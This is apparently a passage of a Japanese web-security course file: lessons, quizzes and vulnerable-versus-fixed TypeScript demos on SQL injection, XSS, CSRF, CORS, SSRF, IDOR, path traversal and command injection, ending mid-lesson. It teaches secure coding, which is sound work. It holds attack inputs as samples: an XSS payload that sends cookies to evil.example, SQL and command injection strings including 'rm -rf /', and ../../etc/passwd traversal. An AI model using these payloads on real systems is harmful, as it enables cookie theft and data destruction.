# セキュリティタブ（Web 開発者として「安全に書く・レビューで気づく・事故に対応する」）
# 形式は「穴探し」：危ないコードを読んで、問題の箇所と直し方を答える
# run=True の TS は node で実行し out と一致するか確認、それ以外の TS は tsc で型チェックのみ

PARTS = [
  ("basics", "基礎", [1, 2, 3, 4, 5]),
  ("web", "Webの脆弱性", [6, 7, 8, 9, 10, 11, 12, 13, 14, 15]),
  ("auth", "認証と認可", [16, 17, 18, 19, 20, 21]),
  ("cloud", "クラウドとインフラ", [22, 23, 24, 25, 26, 27, 28]),
  ("supply", "サプライチェーンとCI", [29, 30, 31, 32]),
  ("ops", "検知と対応", [33, 34, 35, 36]),
  ("h-todo", "ハンズオン：TODO API の穴をふさぐ", [201, 202, 203, 204, 205, 206]),
  ("h-jwt", "ハンズオン：JWT の検証を作る", [211, 212, 213, 214, 215]),
  ("h-scan", "ハンズオン：シークレットスキャナを作る", [221, 222, 223, 224]),
  ("h-rate", "ハンズオン：レート制限を作る", [231, 232, 233, 234]),
]

LESSONS = []
def L(**kw):
    LESSONS.append(kw)

def Q(q, choices, why, code=None):
    d = {"q": q, "choices": choices, "why": why}
    if code: d["code"] = code
    return d

# ───────────────────────── 基礎 ─────────────────────────
L(id=1, title="何を守るのか", goal="CIA と脅威モデリング（STRIDE）",
  points=[
    "守るものは 3 つ：<b>機密性</b>（見られない）、<b>完全性</b>（書き換えられない）、<b>可用性</b>（使い続けられる）。頭文字で <b>CIA</b>。",
    "<b>脅威モデリング</b>は「何を作っているか → 何がまずいことになりうるか → どう防ぐか → それで十分か」を設計の段階で考えること。",
    "まずいことの洗い出しには <b>STRIDE</b>：なりすまし（Spoofing）、改ざん（Tampering）、否認（Repudiation）、情報漏えい（Information disclosure）、サービス停止（DoS）、権限昇格（Elevation of privilege）。",
    "現場では、データの流れの図を描いて、<b>信頼の境界</b>（ブラウザ→API、API→DB など）をまたぐところを重点的に見る。"
  ],
  lang="sh",
  code=r'''# TODO アプリを STRIDE で見てみる

[ブラウザ] --HTTPS--> [API (Express)] ----> [PostgreSQL]
     ↑ 信頼の境界          ↑ 信頼の境界

S なりすまし   他人のセッション Cookie を盗んでログインする
              → HttpOnly Cookie、パスキー、多要素認証
T 改ざん       リクエストの user_id を書き換えて他人の TODO を消す
              → サーバー側で持ち主を確認する（認可）
R 否認        「消していない」と言われても証拠がない
              → 誰が・いつ・何をしたかを監査ログに残す
I 情報漏えい   エラー画面に SQL やスタックトレースが出る
              → 詳細はログだけ、利用者には汎用のメッセージ
D サービス停止 ログイン API に大量のリクエスト
              → レート制限、WAF
E 権限昇格     一般ユーザーが管理 API を叩ける
              → ルートごとに権限を確認する''',
  quiz=[
    Q("エラー画面にスタックトレースが表示される問題は、STRIDE のどれ？", ["情報漏えい（I）", "なりすまし（S）", "否認（R）", "サービス停止（D）"],
      "攻撃者にとっては、使っているライブラリや SQL の構造がわかる手がかりになる。"),
    Q("監査ログ（誰が・いつ・何をした）が主に防ぐのは？", ["否認（R）", "改ざん（T）", "権限昇格（E）", "サービス停止（D）"],
      "後から「やっていない」と言えなくする。事故の調査にも使う。"),
    Q("脅威モデリングで特に注意して見るべき場所は？", ["信頼の境界をまたぐところ（ブラウザ→API など）", "CSS のファイル", "テストコード", "README"],
      "外から来たデータは全部疑う。境界で検証・認証・認可をする。"),
  ])

L(id=2, title="暗号の道具箱", goal="ハッシュ・共通鍵・公開鍵・署名の使い分け",
  points=[
    "<b>ハッシュ</b>（SHA-256）：元に戻せない指紋。同じ入力なら同じ値。改ざんの検出に使う。鍵はない。",
    "<b>HMAC</b>：ハッシュ＋秘密鍵。「鍵を知っている人が作った」ことがわかる。Webhook の検証や JWT（HS256）で使う。",
    "<b>共通鍵暗号</b>（AES-GCM）：同じ鍵で暗号化・復号。速い。GCM は改ざんも検出できる。<b>公開鍵暗号</b>（RSA・ECDH）：公開鍵で暗号化して秘密鍵で復号。鍵を渡す問題を解決する。",
    "<b>デジタル署名</b>（Ed25519・ECDSA）：秘密鍵で署名、公開鍵で検証。誰でも検証できるが、作れるのは秘密鍵の持ち主だけ。暗号は<b>自作しない</b>。node:crypto などの標準を使う。"
  ],
  lang="ts", run=True,
  code=r'''import { createHash, createHmac, generateKeyPairSync, sign, verify } from "node:crypto";

// ハッシュ：誰でも計算できる
const h = createHash("sha256").update("hello").digest("hex");
console.log(h.slice(0, 16));

// HMAC：鍵を知っている人だけが作れる
const key = "webhook-secret";
const mac = createHmac("sha256", key).update('{"event":"paid"}').digest("hex");
console.log(mac.length); // 32 バイト = 16 進で 64 文字

// 署名：秘密鍵で署名し、公開鍵で誰でも検証できる
const { publicKey, privateKey } = generateKeyPairSync("ed25519");
const msg = Buffer.from("release v1.2.0");
const sig = sign(null, msg, privateKey);
console.log(verify(null, msg, publicKey, sig));                       // true
console.log(verify(null, Buffer.from("release v9.9.9"), publicKey, sig)); // false''',
  out="2cf24dba5fb0a30e\n64\ntrue\nfalse\n",
  quiz=[
    Q("Stripe などの Webhook が本物かを確かめるのに使われるのは？", ["HMAC（共有した秘密鍵で計算した値を比べる）", "SHA-256 だけ", "Base64", "公開鍵暗号での暗号化"],
      "ハッシュだけだと攻撃者も同じ値を計算できる。鍵が必要。"),
    Q("ソフトウェアの配布物に付ける署名を、利用者が検証するのに必要なのは？", ["配布元の公開鍵", "配布元の秘密鍵", "共通鍵", "パスワード"],
      "秘密鍵は配布元だけが持つ。だから署名は配布元しか作れない。"),
    Q("<code>Base64</code> は暗号化？", ["いいえ。ただの表現の変換で、誰でも元に戻せる", "はい、AES と同じ", "はい、ハッシュの一種", "鍵があれば暗号化"],
      "JWT の中身も Base64URL なので、誰でも読める。秘密は入れない。"),
  ])

L(id=3, title="HTTPS が守るもの", goal="TLS で守られること・守られないこと",
  points=[
    "<b>TLS</b>（HTTPS）は通信路を守る：盗み見（機密性）、書き換え（完全性）、なりすましたサーバー（証明書で相手を確認）。",
    "守らないもの：サーバーの中の処理の穴、ブラウザに保存したデータ、相手が本物の悪いサイトであること（悪いサイトも普通に証明書を取れる）。",
    "<b>HSTS</b>（<code>Strict-Transport-Security</code>）で「このドメインは必ず HTTPS」とブラウザに覚えさせる。最初の HTTP 接続を狙った攻撃を防ぐ。",
    "AWS では ALB や CloudFront で TLS を終端するのが一般的。証明書は ACM（無料・自動更新）。TLS 1.2 以上にする。"
  ],
  lang="sh",
  code=r'''# 証明書と TLS のバージョンを確認する
$ curl -sv https://example.com -o /dev/null 2>&1 | grep -E "SSL connection|subject:|expire"
* SSL connection using TLSv1.3 / TLS_AES_256_GCM_SHA384
*  subject: CN=example.com
*  expire date: Mar  1 23:59:59 2027 GMT

# HSTS ヘッダ（1 年間は HTTPS だけで接続させる）
$ curl -sI https://example.com | grep -i strict
strict-transport-security: max-age=31536000; includeSubDomains

# 古い TLS 1.0 を受け付けていないか（接続できなければ OK）
$ openssl s_client -connect example.com:443 -tls1 </dev/null
... handshake failure''',
  quiz=[
    Q("HTTPS のサイトで起きうる問題は？", ["SQL インジェクション（サーバーの中の穴）", "通信の盗み見", "通信の途中での書き換え", "どれも起きない"],
      "TLS は通信路を守るだけ。アプリの穴は別。"),
    Q("鍵マーク（有効な証明書）が出ているサイトについて正しいのは？", ["通信先のドメインが証明書と一致している。ただし安全な運営者とは限らない", "必ず安全な会社が運営している", "フィッシングサイトではない", "パスワードを入れて大丈夫"],
      "フィッシングサイトも無料の証明書を普通に取っている。"),
    Q("HSTS の目的は？", ["次回以降、HTTP で接続しようとしても必ず HTTPS にする", "証明書を自動更新する", "通信を速くする", "Cookie を暗号化する"],
      "最初の http:// へのアクセスを盗み見・書き換えされるのを防ぐ。"),
  ])

L(id=4, title="パスワードの保存", goal="遅いハッシュ・ソルト・定数時間の比較",
  points=[
    "パスワードは<b>平文でも、暗号化でもなく</b>、遅いハッシュで保存する：<b>argon2id</b>・<b>scrypt</b>・<b>bcrypt</b>。SHA-256 は速すぎて、総当たりの攻撃に向いてしまう。",
    "<b>ソルト</b>：ユーザーごとのランダムな値を混ぜる。同じパスワードでも別のハッシュになり、事前計算の表（レインボーテーブル）が使えなくなる。",
    "比較は <code>timingSafeEqual</code>（どこで違っても同じ時間）。<code>===</code> は最初の違う文字で止まるので、時間の差から情報が漏れうる。",
    "パスワードのルール：長さ（12 文字以上）を重視し、漏えい済みのパスワードを拒否する。定期的な変更の強制は、今は推奨されていない（NIST）。"
  ],
  lang="ts", run=True,
  code=r'''import { randomBytes, scryptSync, timingSafeEqual } from "node:crypto";

// ✗ 危ない：速いハッシュ、ソルトなし
//   createHash("sha256").update(pw).digest("hex")

// ○ ソルト付きの scrypt（意図的に遅い）
function hash(pw: string): string {
  const salt = randomBytes(16);
  return salt.toString("hex") + ":" + scryptSync(pw, salt, 32).toString("hex");
}
function check(pw: string, stored: string): boolean {
  const [salt, key] = stored.split(":").map(x => Buffer.from(x, "hex"));
  return timingSafeEqual(scryptSync(pw, salt, key.length), key);
}

const a = hash("correct horse battery");
const b = hash("correct horse battery");
console.log(a === b);                            // ソルトが違うので別の値
console.log(check("correct horse battery", a));
console.log(check("correct horse batterY", a));''',
  out="false\ntrue\nfalse\n",
  quiz=[
    Q("パスワードの保存に SHA-256 が向かない理由は？", ["速すぎて、1 秒に何十億回も試されてしまう", "元に戻せてしまう", "長すぎる", "ソルトが使えない"],
      "argon2id・scrypt・bcrypt は、わざと遅く（メモリも多く）作ってある。"),
    Q("同じパスワードの 2 人のハッシュが別の値になるのは？", ["ユーザーごとに違うソルトを混ぜているから", "時刻を混ぜているから", "ハッシュが毎回ランダムだから", "メールアドレスで暗号化しているから"],
      "ソルトは秘密ではなく、ハッシュと一緒に保存してよい。"),
    Q("パスワードをハッシュではなく AES で暗号化して保存すると？", ["鍵が漏れたら全員のパスワードが元に戻せる", "ハッシュより安全", "ログインできなくなる", "法律で禁止されている"],
      "パスワードは確認できればよく、元に戻す必要はない。だから一方向のハッシュ。"),
  ])

L(id=5, title="安全な乱数とトークン", goal="Math.random を秘密に使わない",
  points=[
    "<code>Math.random()</code> は<b>予測できる</b>ことがある乱数。ゲームには十分だが、セッション ID・パスワード再設定のトークン・API キーには使わない。",
    "秘密には <code>crypto.randomBytes(32)</code> や <code>crypto.randomUUID()</code>（暗号論的に安全な乱数）。",
    "長さの目安は 128 ビット以上（16 バイト以上）。32 バイトなら総当たりは現実的に不可能。",
    "パスワード再設定のトークン：1 回だけ使える・期限は短く（15〜60 分）・DB にはハッシュで保存（漏れても使えない）。"
  ],
  lang="ts", run=True,
  code=r'''import { randomBytes, randomUUID, createHash } from "node:crypto";

// ✗ 危ない：予測できる・短い
const weak = Math.random().toString(36).slice(2, 8);
console.log(weak.length <= 6);

// ○ 32 バイト（256 ビット）の安全な乱数
const token = randomBytes(32).toString("base64url");
console.log(token.length); // 43 文字

// ○ UUID v4（122 ビットがランダム）
console.log(randomUUID().length);

// パスワード再設定：利用者にはトークン、DB にはそのハッシュを保存
const stored = createHash("sha256").update(token).digest("hex");
console.log(stored.length);''',
  out="true\n43\n36\n64\n",
  quiz=[
    Q("セッション ID の生成に使うべきなのは？", ["crypto.randomBytes", "Math.random", "Date.now()", "ユーザー ID の連番"],
      "連番や時刻は推測できる。Math.random は暗号用ではない。"),
    Q("再設定トークンを DB にハッシュで保存する理由は？", ["DB が漏れても、そのままでは使えないようにするため", "DB の容量を減らすため", "検索を速くするため", "期限を管理するため"],
      "トークンはパスワードと同じくらい強い力を持つ。"),
    Q("再設定トークンとして適切なのは？", ["32 バイトの乱数・1 回限り・30 分で期限切れ", "6 桁の数字・無期限", "ユーザー ID を Base64 にしたもの", "メールアドレスのハッシュ"],
      "推測できない・使い回せない・すぐ期限が切れる、の 3 つ。"),
  ])

# ───────────────────────── Webの脆弱性 ─────────────────────────
L(id=6, title="SQL インジェクション", goal="文字列の連結ではなくプレースホルダ",
  points=[
    "入力を SQL の文字列に<b>連結</b>すると、入力の中の <code>'</code> で SQL の構造が変わってしまう。データを盗まれたり、消されたりする。",
    "直し方は<b>プレースホルダ</b>（<code>?</code> や <code>$1</code>）。値は SQL とは別に送られるので、どんな文字でも「ただの値」として扱われる。",
    "ORM（Prisma など）も、生の SQL を書く関数（<code>$queryRawUnsafe</code> など）で連結すると同じ穴になる。",
    "テーブル名や <code>ORDER BY</code> の列名はプレースホルダにできない。許可した名前のリストから選ぶ。"
  ],
  lang="ts", run=True,
  code=r'''import { DatabaseSync } from "node:sqlite";
const db = new DatabaseSync(":memory:");
db.exec(`CREATE TABLE users (name TEXT, role TEXT);
         INSERT INTO users VALUES ('alice','user'), ('bob','admin');`);

const input = "x' OR '1'='1";

// ✗ 危ない：連結
const bad = db.prepare(`SELECT name FROM users WHERE name = '${input}'`).all();
console.log(bad.length); // 全員が返る

// ○ プレースホルダ
const good = db.prepare("SELECT name FROM users WHERE name = ?").all(input);
console.log(good.length);

// ○ 列名は許可リストから選ぶ
const SORT = { name: "name", role: "role" } as const;
const key = "role; DROP TABLE users" as string;
const col = SORT[key as keyof typeof SORT] ?? "name";
console.log(db.prepare(`SELECT name FROM users ORDER BY ${col}`).all().length);''',
  out="2\n0\n2\n",
  quiz=[
    Q("<code>WHERE name = '${input}'</code> に <code>x' OR '1'='1</code> が入ると？", ["条件が常に真になり、全件が返る", "エラーになるだけ", "x という名前を探す", "何も返らない"],
      "入力の <code>'</code> で文字列が閉じられ、<code>OR '1'='1'</code> が SQL として解釈される。"),
    Q("プレースホルダで防げる理由は？", ["値が SQL の文とは別に渡され、構造を変えられないから", "' を削除するから", "入力を暗号化するから", "SQL を速くするから"],
      "エスケープを自分で書くより確実。"),
    Q("<code>ORDER BY</code> の列名をユーザーに選ばせるときは？", ["許可した列名のリストから選ぶ", "プレースホルダ ? で渡す", "そのまま連結する", "' を取り除いて連結する"],
      "識別子（列名・テーブル名）はプレースホルダにできない。"),
  ])

L(id=7, title="XSS（クロスサイトスクリプティング）", goal="出力するときにエスケープする",
  points=[
    "利用者の入力を HTML にそのまま埋めると、<code>&lt;script&gt;</code> などが実行される。Cookie やトークンが盗まれ、本人として操作される。",
    "直し方は<b>出力する場所に合わせたエスケープ</b>。HTML なら <code>&amp; &lt; &gt; \" '</code> を変換する。",
    "React は <code>{text}</code> を自動でエスケープする。危ないのは <code>dangerouslySetInnerHTML</code>、<code>href={userUrl}</code>（<code>javascript:</code> が入る）、<code>innerHTML</code>。",
    "HTML を許可したいとき（ブログの本文など）は DOMPurify などのサニタイザを通す。さらに CSP（次の回）で被害を小さくする。"
  ],
  lang="ts", run=True,
  code=r'''const name = `<img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">`;

// ✗ 危ない：そのまま埋め込む
const bad = `<p>こんにちは、${name} さん</p>`;
console.log(bad.includes("<img"));

// ○ HTML 用にエスケープする
const esc = (s: string) => s.replace(/[&<>"']/g, c =>
  ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]!);
const good = `<p>こんにちは、${esc(name)} さん</p>`;
console.log(good.includes("<img"));

// ○ URL は http(s) だけを許可する（javascript: を防ぐ）
const safeUrl = (u: string) => /^https?:\/\//i.test(u) ? u : "#";
console.log(safeUrl("javascript:alert(1)"));
console.log(safeUrl("https://example.com"));''',
  out="true\nfalse\n#\nhttps://example.com\n",
  quiz=[
    Q("React で XSS が起きうるのは？", ["dangerouslySetInnerHTML に利用者の入力を渡す", "<code>{comment}</code> と書いて表示する", "useState に入力を入れる", "props で文字列を渡す"],
      "<code>{}</code> の中の文字列は React が自動でエスケープする。"),
    Q("<code>&lt;a href={user.website}&gt;</code> の危険は？", ["javascript: で始まる URL を入れられると、クリックでスクリプトが動く", "危険はない", "リンクが切れる", "SEO が下がる"],
      "http: / https: だけを許可する。"),
    Q("XSS の対策として一番の基本は？", ["出力する場所（HTML・属性・URL・JS）に合わせてエスケープする", "入力から &lt; を全部消す", "HTTPS にする", "パスワードを長くする"],
      "入力時のフィルタだけでは、出力先ごとの違いに対応できない。"),
  ])

L(id=8, title="CSP とセキュリティヘッダ", goal="被害を小さくする「もう一枚の壁」",
  points=[
    "<b>CSP</b>（Content-Security-Policy）：読み込んでよいスクリプトの出どころをブラウザに伝える。XSS が起きても、外部スクリプトやインラインスクリプトを止められる。",
    "<code>default-src 'self'</code> を基本に、必要なものだけ足す。<code>'unsafe-inline'</code> は CSP の効果をほぼ消すので避ける（どうしても必要なら nonce を使う）。",
    "ほかの定番ヘッダ：<code>X-Content-Type-Options: nosniff</code>、<code>frame-ancestors 'none'</code>（クリックジャッキング対策）、<code>Referrer-Policy</code>、HSTS。",
    "まずは <code>Content-Security-Policy-Report-Only</code> で違反を集めて、壊れないことを確認してから本番で有効にする。Express なら helmet でまとめて設定できる。"
  ],
  lang="ts",
  code=r'''import express from "express";
const app = express();

app.disable("x-powered-by"); // 使っているフレームワークを教えない

app.use((_req, res, next) => {
  res.set({
    "Content-Security-Policy": [
      "default-src 'self'",                  // 基本は自分のドメインだけ
      "script-src 'self' https://js.stripe.com",
      "img-src 'self' data: https:",
      "object-src 'none'",
      "frame-ancestors 'none'",              // 他のサイトの iframe に入れさせない
    ].join("; "),
    "X-Content-Type-Options": "nosniff",
    "Referrer-Policy": "strict-origin-when-cross-origin",
    "Strict-Transport-Security": "max-age=31536000; includeSubDomains",
  });
  next();
});''',
  quiz=[
    Q("この CSP で、XSS で注入された <code>&lt;script src=\"https://evil.example/x.js\"&gt;</code> は？", ["ブロックされる（script-src に含まれないため）", "実行される", "警告だけ出る", "Stripe 経由で実行される"],
      "CSP は XSS の穴そのものではなく、穴を突かれたときの被害を小さくする。"),
    Q("<code>script-src 'unsafe-inline'</code> を足すと？", ["インラインの &lt;script&gt; や onclick が実行でき、XSS 対策の効果がほぼなくなる", "外部スクリプトだけが許可される", "より安全になる", "CSS だけに効く"],
      "必要なら、ページごとに変わる nonce を使う。"),
    Q("<code>frame-ancestors 'none'</code> が防ぐのは？", ["ほかのサイトに iframe で埋め込まれて、透明なボタンを押させる攻撃（クリックジャッキング）", "SQL インジェクション", "画像の読み込み", "Cookie の盗難"],
      "昔の X-Frame-Options: DENY と同じ役割。"),
  ])

L(id=9, title="CSRF", goal="ほかのサイトから勝手に送られるリクエスト",
  points=[
    "<b>CSRF</b>：利用者がログイン中に悪いサイトを開くと、そのサイトのフォームから本物のサイトへリクエストが送られる。ブラウザは Cookie を自動で付けるので、本人の操作として通ってしまう。",
    "基本の対策は Cookie の <code>SameSite=Lax</code>（今のブラウザの既定値）。ほかのサイトからの POST には Cookie が付かない。",
    "加えて、状態を変えるリクエストでは <code>Origin</code> ヘッダを確認する。または CSRF トークン（フォームに埋めたランダムな値）を確認する。",
    "GET で状態を変えない（<code>GET /delete?id=1</code> は NG）。<code>&lt;img src&gt;</code> だけで実行されてしまう。"
  ],
  lang="ts",
  code=r'''import express from "express";
const app = express();
const ORIGIN = "https://todo.example.com";

// ✗ 危ない：GET で削除できる（<img src=".../todos/1/delete"> で実行される）
// app.get("/todos/:id/delete", ...)

// ○ 状態を変えるメソッドは Origin を確認する
app.use((req, res, next) => {
  if (["GET", "HEAD", "OPTIONS"].includes(req.method)) return next();
  if (req.headers.origin !== ORIGIN) {
    return res.status(403).json({ error: "bad origin" });
  }
  next();
});

app.delete("/todos/:id", (req, res) => {
  // ... 認可の確認と削除
  res.status(204).end();
});

// Cookie は SameSite=Lax（または Strict）で発行する
// Set-Cookie: sid=...; HttpOnly; Secure; SameSite=Lax''',
  quiz=[
    Q("CSRF が成立する理由は？", ["ブラウザが、ほかのサイトから送られたリクエストにも Cookie を自動で付けていたから", "パスワードが弱いから", "HTTPS ではないから", "XSS があるから"],
      "SameSite で、この自動送信を制限できる。"),
    Q("<code>SameSite=Lax</code> の Cookie が送られないのは？", ["ほかのサイトのフォームから POST されたとき", "同じサイト内の POST", "リンクをクリックして移動したとき（GET）", "自分で URL を入力したとき"],
      "Lax はトップレベルの GET の移動では送られる。だから GET で状態を変えてはいけない。"),
    Q("API をトークン（Authorization ヘッダ）だけで認証している場合、CSRF は？", ["基本的に起きない（ブラウザが自動で付けないため）", "Cookie より起きやすい", "必ず起きる", "CORS で起きる"],
      "ただしトークンを localStorage に置くと XSS で盗まれやすい。トレードオフがある。"),
  ])

L(id=10, title="CORS の正しい設定", goal="「誰が読めるか」を広げすぎない",
  points=[
    "ブラウザは通常、ほかのオリジンへのリクエストの<b>レスポンスを読ませない</b>（同一オリジンポリシー）。<b>CORS</b> は「このオリジンなら読んでよい」とサーバーが許可する仕組み。",
    "CORS は<b>守る仕組みではなく、制限を緩める仕組み</b>。設定を間違えると穴が開く。",
    "危ない設定：リクエストの <code>Origin</code> をそのまま <code>Access-Control-Allow-Origin</code> に返して、<code>Allow-Credentials: true</code> も付ける。どのサイトからでも、Cookie 付きでデータを読めてしまう。",
    "正しくは、許可するオリジンを<b>完全一致</b>のリストで持つ。<code>endsWith(\"example.com\")</code> のような判定は <code>evil-example.com</code> を通してしまう。"
  ],
  lang="ts", run=True,
  code=r'''const ALLOWED = new Set(["https://app.example.com", "https://admin.example.com"]);

// ✗ 危ない：どこから来ても許可（Cookie 付き）
function badCors(origin: string) {
  return { "Access-Control-Allow-Origin": origin, "Access-Control-Allow-Credentials": "true" };
}

// ✗ 危ない：後ろが一致するだけで許可
const badCheck = (o: string) => o.endsWith("example.com");

// ○ 完全一致のリスト
function cors(origin: string | undefined): Record<string, string> {
  if (!origin || !ALLOWED.has(origin)) return {};
  return {
    "Access-Control-Allow-Origin": origin,
    "Access-Control-Allow-Credentials": "true",
    "Vary": "Origin", // キャッシュがオリジンごとに分かれるように
  };
}

console.log(badCors("https://evil.example")["Access-Control-Allow-Origin"]);
console.log(badCheck("https://evil-example.com"));
console.log(Object.keys(cors("https://evil-example.com")).length);
console.log(cors("https://app.example.com")["Access-Control-Allow-Origin"]);''',
  out="https://evil.example\ntrue\n0\nhttps://app.example.com\n",
  quiz=[
    Q("CORS について正しいのは？", ["同一オリジンポリシーの制限を緩める仕組み。攻撃を防ぐ仕組みではない", "サーバーを攻撃から守る仕組み", "curl からのアクセスも止める", "CSRF を完全に防ぐ"],
      "curl やサーバー間の通信は CORS の影響を受けない。ブラウザだけの仕組み。"),
    Q("<code>o.endsWith(\"example.com\")</code> で許可すると通ってしまうのは？", ["https://evil-example.com", "https://example.org", "http://localhost", "どれも通らない"],
      "ドメインの判定は完全一致のリストにする。"),
    Q("<code>Vary: Origin</code> を付ける理由は？", ["CDN などのキャッシュが、別のオリジン向けのレスポンスを返してしまうのを防ぐ", "CORS を無効にする", "速くする", "Cookie を送る"],
      "オリジンによってヘッダが変わるレスポンスには必要。"),
  ])

L(id=11, title="SSRF", goal="サーバーに内部へアクセスさせる攻撃",
  points=[
    "<b>SSRF</b>：「URL を渡すと画像を取ってくる」のような機能で、サーバーに<b>内部の URL</b> を取りに行かせる攻撃。",
    "特に危ないのは、クラウドの<b>メタデータ</b>（<code>http://169.254.169.254/</code>）。EC2 の IAM ロールの一時的な認証情報が取れてしまうことがある。",
    "対策：取りに行く先を許可リストにする。名前解決した後の IP が、プライベート（10.x・172.16-31.x・192.168.x）、ループバック（127.x）、リンクローカル（169.254.x）なら拒否する。リダイレクト先も同じように確認する。",
    "AWS では <b>IMDSv2</b> を必須にする（トークンを先に PUT で取得しないと使えない）。単純な SSRF ではメタデータに届かなくなる。"
  ],
  lang="ts", run=True,
  code=r'''import { isIP } from "node:net";

// 名前解決した後の IP が「内部」かどうか（IPv4 の例）
function isInternal(ip: string): boolean {
  if (isIP(ip) !== 4) return true; // この例では IPv4 以外は拒否
  const [a, b] = ip.split(".").map(Number);
  return a === 10 || a === 127 || a === 0 ||
    (a === 172 && b >= 16 && b <= 31) ||
    (a === 192 && b === 168) ||
    (a === 169 && b === 254); // メタデータ
}

console.log(isInternal("169.254.169.254"));
console.log(isInternal("10.0.3.7"));
console.log(isInternal("93.184.216.34"));

// 取りに行くときの流れ
// 1. URL を解析して、https だけを許可
// 2. dns.lookup で IP にしてから isInternal で確認（名前だけで判断しない）
// 3. 確認した IP に接続する（確認と接続の間で DNS が変わる攻撃を防ぐ）
// 4. redirect: "manual" にして、リダイレクト先も 1 から確認する''',
  out="true\ntrue\nfalse\n",
  quiz=[
    Q("SSRF で EC2 から狙われやすいのは？", ["169.254.169.254 のメタデータ（IAM ロールの認証情報）", "S3 の公開バケット", "Route 53", "CloudFront"],
      "IMDSv2 を必須にして、IAM ロールの権限も最小にする。"),
    Q("ホスト名の文字列だけで内部かを判定するのがまずい理由は？", ["internal.evil.example が 10.0.0.1 に名前解決されるようにできるから", "大文字小文字が違うから", "IPv6 があるから", "遅いから"],
      "名前解決した後の IP で判定する。"),
    Q("<code>fetch(url)</code> の既定の動作で注意が必要なのは？", ["リダイレクトを自動でたどるので、外部 URL から内部 URL へ飛ばされうる", "HTTPS を使えない", "タイムアウトがない", "JSON しか取れない"],
      "<code>redirect: \"manual\"</code> にして、行き先を毎回確認する。"),
  ])

L(id=12, title="認可の不備（IDOR）", goal="ログインしているかだけでなく、誰のものかを確認する",
  points=[
    "<b>IDOR</b>：URL の ID を変えるだけで、他人のデータが見えたり消せたりする。OWASP Top 10 の 1 位（アクセス制御の不備）の代表例。",
    "<b>認証</b>（誰か）と<b>認可</b>（何をしてよいか）は別。<code>/todos/:id</code> では「ログインしているか」に加えて「その TODO の持ち主か」を確認する。",
    "SQL の条件に持ち主を入れるのが確実：<code>WHERE id = ? AND owner_id = ?</code>。",
    "他人のものなら 403 より <b>404</b> を返すことが多い（存在すること自体を教えない）。ID を UUID にしても推測しにくくなるだけで、確認の代わりにはならない。"
  ],
  lang="ts", run=True,
  code=r'''import { DatabaseSync } from "node:sqlite";
const db = new DatabaseSync(":memory:");
db.exec(`CREATE TABLE todos (id INTEGER PRIMARY KEY, owner_id INTEGER, title TEXT);
         INSERT INTO todos VALUES (1, 100, 'alice の TODO'), (2, 200, 'bob の秘密');`);

const me = 100; // ログイン中のユーザー（セッションから取る。リクエストの値は信じない）

// ✗ 危ない：ID だけで探す
const bad = db.prepare("SELECT title FROM todos WHERE id = ?").get(2);
console.log(bad?.title);

// ○ 持ち主も条件に入れる
const good = db.prepare("SELECT title FROM todos WHERE id = ? AND owner_id = ?").get(2, me);
console.log(good ?? "404 Not Found");''',
  out="bob の秘密\n404 Not Found\n",
  quiz=[
    Q("<code>DELETE /todos/:id</code> で必要な確認は？", ["ログインしていること、かつ、その TODO の持ち主であること", "ログインしていることだけ", "ID が数字であることだけ", "CSRF トークンだけ"],
      "認証だけで認可がないのが IDOR。"),
    Q("ID を連番から UUID に変えれば IDOR は解決？", ["解決しない。推測しにくくなるだけで、ID が漏れれば同じこと", "解決する", "UUID は暗号化されているので解決する", "UUID は 1 回しか使えないので解決する"],
      "ID は URL・ログ・共有リンクなどから漏れる。必ずサーバー側で確認する。"),
    Q("ログイン中のユーザー ID はどこから取る？", ["サーバーのセッション（または検証済みのトークン）", "リクエストボディの userId", "クエリの ?user=", "Referer ヘッダ"],
      "クライアントから来た値は、いくらでも書き換えられる。"),
  ])

L(id=13, title="パストラバーサル", goal="ファイル名に ../ を入れられる",
  points=[
    "<code>/files?name=report.pdf</code> のような機能で、<code>../../etc/passwd</code> を渡されると、置き場所の外のファイルが読まれる。",
    "<code>path.join(BASE, name)</code> だけでは防げない。<code>join</code> は <code>..</code> を素直に解釈する。",
    "対策：<code>path.resolve</code> で絶対パスにして、<b>置き場所のフォルダの中か</b>を確認する（<code>BASE + path.sep</code> で始まるか）。",
    "そもそも利用者にファイル名を指定させず、DB の ID で管理して、保存名はサーバーが決める（UUID など）のが一番安全。"
  ],
  lang="ts", run=True,
  code=r'''import { resolve, join, sep } from "node:path";

const BASE = resolve("/srv/uploads");

// ✗ 危ない
console.log(join(BASE, "../../etc/passwd"));

// ○ 解決した後のパスがフォルダの中か確認する
function safePath(name: string): string | null {
  const p = resolve(BASE, name);
  return p.startsWith(BASE + sep) ? p : null;
}
console.log(safePath("../../etc/passwd"));
console.log(safePath("2026/report.pdf"));
console.log(safePath("/etc/passwd"));          // 絶対パスも resolve で外に出る
console.log(safePath("../uploads-old/x.pdf")); // sep を付けないと通ってしまう例''',
  out="/etc/passwd\nnull\n/srv/uploads/2026/report.pdf\nnull\nnull\n",
  quiz=[
    Q("<code>join(\"/srv/uploads\", \"../../etc/passwd\")</code> の結果は？", ["/etc/passwd", "/srv/uploads/../../etc/passwd のまま", "エラー", "/srv/uploads/etc/passwd"],
      "join は .. を解決する。だから join の後に確認が必要。"),
    Q("<code>p.startsWith(BASE)</code> だけ（sep なし）だと通ってしまうのは？", ["/srv/uploads-old/x.pdf", "/srv/uploads/a.pdf", "/etc/passwd", "どれも通らない"],
      "末尾に区切り文字を付けて、フォルダ名の前方一致の抜けを防ぐ。"),
    Q("一番安全な設計は？", ["保存名はサーバーが決め（UUID）、利用者には DB の ID で指定させる", "../ を削除する", "拡張子をチェックする", "ファイル名を Base64 にする"],
      "../ の削除は、....// のような書き方で回避されることがある。"),
  ])

L(id=14, title="コマンドインジェクション", goal="シェルに文字列を渡さない",
  points=[
    "<code>exec(`convert ${file} out.png`)</code> のように<b>シェル</b>にコマンドの文字列を渡すと、<code>; rm -rf /</code> や <code>$(...)</code> が実行される。",
    "対策は <code>execFile</code> / <code>spawn</code> に<b>引数を配列で</b>渡すこと。シェルを通さないので、<code>;</code> や <code>$()</code> はただの文字になる。",
    "<code>spawn(..., { shell: true })</code> は exec と同じく危ない。",
    "引数が <code>-</code> で始まると、オプションとして解釈されることがある（<code>--output=/etc/x</code>）。<code>--</code> を挟むか、値を検証する。"
  ],
  lang="ts", run=True,
  code=r'''import { execSync, execFileSync } from "node:child_process";

const name = "hello; echo HACKED";

// ✗ 危ない：シェルが ; を解釈する
